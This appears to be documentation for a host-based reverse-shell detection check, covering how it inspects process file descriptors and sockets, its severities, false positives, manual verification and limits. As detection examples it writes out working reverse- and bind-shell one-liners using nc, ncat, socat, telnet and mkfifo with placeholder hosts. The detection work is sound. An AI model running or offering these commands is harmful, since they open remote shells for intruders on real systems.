# reverse-shell — shells and interpreters wired to a network connection

**ATT&CK:** T1059.004 (Command and Scripting Interpreter: Unix Shell),
T1059, T1071 (Application Layer Protocol)
**Tier:** quick (live system only)

A reverse shell needs no file on disk, no listening port and no account:
a shell is started with a network connection as its input and output, and
whoever is at the other end types commands. No other check sees that. This
one looks at what the first three open files of every process are.

SSH never looks like this. A login gets a terminal (`/dev/pts/N`), and
`ssh host command`, `scp`, `rsync` and Ansible get pipes or Unix socket
pairs. Those are not network sockets and are never reported.

## What it looks at

For every running process, the links `/proc/PID/fd/0`, `1` and `2`
(standard input, output and error). Nothing is opened or attached to.

1. **A connection as standard input or output.** When a link is a socket,
   its inode is looked up in the socket tables of the process's network
   namespace (`/proc/PID/net/tcp`, `tcp6`, `udp`, `udp6`, `unix`). Only
   **connected TCP and UDP sockets** count. Not counted: Unix sockets
   (`ssh host command`, the journal stream of a systemd service),
   listening TCP sockets (FastCGI programs and inetd `wait` services get
   the listener as standard input) and UDP sockets without a peer (inetd
   datagram services).

   A socket that is in no table of the process's own namespace is looked
   for in every other network namespace that has a process: a socket stays
   listed where it was created, so moving to a new namespace (`unshare -n`)
   does not hide a connection.

   What the process is, is decided by **the program file it runs**
   (`/proc/PID/exe`), never by the name or command line it shows:
   - a **shell** (`sh`, `bash`, `dash`, `ash`, `zsh`, `ksh`, `mksh`, `csh`,
     `tcsh`, `fish`, ...; BusyBox when called as `sh`/`ash`);
   - a **script interpreter** (`python*`, `pypy*`, `perl*`, `ruby*`,
     `php*`, `lua*`, `node`, `tclsh`, `expect`, `pwsh`);
   - a program **no package installed**. Its file is first compared (size,
     then SHA-256) with the system's shells (`/etc/shells` and the usual
     paths), so `cp /bin/bash /usr/local/bin/httpd-helper` is still a
     shell;
   - anything else that a package installed (`sshd -i`, `in.tftpd`, an
     inetd-style service) is not reported.

   For shells and interpreters the command line says **where the code
   comes from**: no script file (`bash -i`, `sh`, `sh -s`: it runs what
   arrives on its input), code on the command line (`python3 -c ...`,
   `perl -e ...`, `bash -c ...`), or a script file. Options are parsed per
   interpreter, so option values are not taken for a script. A "script"
   below `/dev` or `/proc` (`bash /dev/stdin`, `/proc/self/fd/0`) is
   standard input under another name.

2. **A relay tool that feeds a shell.** Some reverse shells keep the
   connection in a helper and give the shell pipes or a terminal:
   `mkfifo f; cat f | sh -i 2>&1 | nc HOST PORT > f`,
   `socat TCP:HOST:PORT EXEC:bash,pty`, `ncat -e /bin/bash HOST PORT`,
   `telnet HOST PORT < f | sh > f`. For processes whose program file is
   `nc`, `ncat`, `netcat`, `socat`, `telnet` (also as BusyBox applets) or
   `openssl s_client` and that hold a connected TCP or UDP socket on any
   descriptor, the check looks for a shell or interpreter **without a
   script file** that the tool started (up to three levels below it), or
   whose input comes through a pipe and that shares a pipe or FIFO with the
   tool's standard input or output.

Processes that share one connection (a shell and the commands started
from it) make one finding, named after the worst of them; the finding
lists their PIDs.

Processes in containers are checked too: a reverse shell in a container is
still someone else's shell on this server. Their package database is not
read, so the "no package installed" rule does not apply to them.

## Severities

| Severity | When |
|---|---|
| Suspicious | A shell or interpreter whose **standard input is a connection** and that was started without a script file or with code on its command line. |
| Suspicious | The same with a script file that lies in a temporary or hidden directory. |
| Suspicious | A program no package installed, wired the same way, whose file is a byte-for-byte copy of a shell. |
| Suspicious | A relay tool with a connection, and a shell without a script file and without `-c` that it started or is piped to. |
| Review | A shell or interpreter with a connection as standard input that runs a **script file** elsewhere (inetd-style handler scripts). |
| Review | A shell or interpreter whose output or error goes to a connection, but not its input. |
| Review | A program **no package installed** that reads from and writes to a connection as standard input and output. |
| Review | BusyBox, called as anything but a shell, wired the same way: one file is shell, netcat and telnetd, and the name is the process's own claim. |
| Review | A relay tool with a connection whose shell runs a command line (`socat ... SYSTEM:"tar c /srv \| gzip"`). |
| — | Programs a package installed (other than shells, interpreters and BusyBox); Unix sockets, listening sockets, unconnected UDP sockets; a relay tool whose child runs a script file. |

Evidence: PIDs (up to 10), user ID, command line (passwords and tokens
replaced by `***`), the peer and local address, the direction, which
descriptors are the connection, the parent process, the script, the shell
a program is a copy of.

**Keys contain no PIDs.** An outgoing connection is keyed by program and
peer address and port (`stdio:/usr/bin/bash|tcp|to|203.0.113.7:4444`). An
incoming one — its local port has a listener, or is below 32768 while the
peer's is not — is keyed by program and local port
(`stdio:/usr/bin/dash|tcp|on|4444`), because the peer changes with every
connection. A script path is appended. The fingerprint is the program
file's size and modification time.

## Common false positives

- **A script as an inetd-style service** (Review): xinetd, inetd,
  `tcpserver` or a systemd socket unit with `Accept=yes` starts
  `/bin/bash /usr/bin/check_mk_agent`, a cluster health check for a load
  balancer, or a Python handler for every connection. Read the script, then
  `spoor accept <ID>`: the key holds the program, the local port and the
  script path, so another script or port is reported again.
- **A hand-installed program as such a service** (Review), for example
  qmail under `tcpserver`.
- **BusyBox services from inetd** (`httpd -i`, `ftpd`, `telnetd -i`) on
  small systems (Review).
- **`socat`/`ncat` running a fixed command** for a data transfer (Review).
- A shell with no script file on a connection has no everyday cause. The
  one deliberate case is a test (`nc -l -p 9000 -e /bin/sh`,
  `systemd-socket-activate --inetd -a -l 9000 bash`), which is a bind
  shell by construction.

## How to verify by hand

```sh
sudo ls -l /proc/PID/exe /proc/PID/fd      # 0, 1, 2 -> socket:[N]
sudo cat /proc/PID/cmdline | tr '\0' ' '; echo
sudo ss -tunp | grep 'pid=PID,'            # where the connection goes
ps -o pid,ppid,user,lstart,args -p PID     # since when, started by what
sudo cat /proc/PID/environ | tr '\0' '\n'  # SSH_CONNECTION, web server variables
```

The parent process and the user tell how it got in: a shell of `www-data`
below a PHP or Java process came through the web application. Before
killing it, note the peer address and look at what the same user owns in
`/tmp`, `/dev/shm`, crontabs and `authorized_keys`: a reverse shell is
usually the first step, not the only one.

## Limits

- **It sees a shell only while it is connected.** The watcher runs the
  check every minute; a session shorter than that can be missed, and a
  closed one leaves nothing for this check.
- **Encrypted and tunnelled shells** that do not put the socket on the
  shell's standard input and are not one of the relay tools are not found:
  a custom implant that relays to a shell on a terminal (Meterpreter,
  Sliver, a Go or Python agent holding the socket on another descriptor),
  `ssh -R`, a web shell. A relay tool copied under another name is not
  recognised as one. `proc-location`, `deleted-exe`, `outbound-conn`,
  `listening-ports` and `webshell` look at those from other sides.
- **SCTP, raw and other socket types** are not in the tables read and are
  not reported; neither is a socket created in a network namespace that no
  process is in any more.
- The script argument is read from the command line, which a process can
  overwrite after it started. A shell cannot do that to itself, and a
  script that reads commands and runs them is still reported (Review), but
  it is a person who must read it.
- Only the open files of the main thread are read. Without root, spoor
  cannot read the open files of other users' processes; a note says how
  many were not checked.
- The direction of a connection is inferred from the ports when no
  listener is left (a `nc -l` that accepted one connection); it only
  affects the wording and the key.
